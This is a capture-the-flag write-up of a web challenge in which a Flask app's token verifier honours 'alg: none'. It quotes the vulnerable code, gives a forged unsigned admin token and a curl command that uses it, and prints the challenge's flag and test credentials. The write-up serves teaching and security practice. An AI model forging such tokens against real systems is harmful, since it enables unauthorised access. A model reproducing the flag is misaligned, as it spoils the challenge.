# Beacon — web

**Flag:** `FLAG{4lg_n0n3_m34ns_n0_l0ck_0n_th3_c0mm4nd3r_d00r}`

> Operator console. Analysts get in with `analyst` / `beacon123`. Commanders get more.

Source given (Flask), plus the live instance `offers.zero-days.shop:PORT`.

## TL;DR

The session token is a JWT-style structure, and the verifier honours `alg: none`. An unsigned token is accepted with no signature check, and `/admin` only reads the `role` claim — so I forge a token that claims `role: admin` and walk in.

## Recon

The app issues a `beacon_session` cookie on login. `/admin` is gated on the role inside that token. The provided `analyst` / `beacon123` credentials log in fine but land on an analyst view with no flag.

## Vulnerability

The token verifier (`tokens.py`):

```python
if algorithm in ("none", "None"):
    return payload
```

When the token header says `alg: none`, the function returns the decoded payload **without verifying any signature**. Downstream, `/admin` trusts the `role` claim verbatim.

## Exploit

Build the two segments by hand — header `{"alg":"none"}`, payload `{"role":"admin"}` — base64url-encode each, join with a `.`, and leave an empty signature segment (trailing dot):

```
eyJhbGciOiJub25lIn0.eyJyb2xlIjoiYWRtaW4ifQ.
```

Send it as the session cookie:

```bash
curl .../admin \
  -H "Cookie: beacon_session=eyJhbGciOiJub25lIn0.eyJyb2xlIjoiYWRtaW4ifQ."
# 200 OK — flag in the response body
```

No login required — the forged token alone is enough; the handed-out `analyst` credentials were never needed.

## Flag

```
FLAG{4lg_n0n3_m34ns_n0_l0ck_0n_th3_c0mm4nd3r_d00r}
```

## What I learned

- `alg: none` is the oldest JWT footgun and still ships. A verifier must pin the expected algorithm, never take it from attacker-controlled header fields.
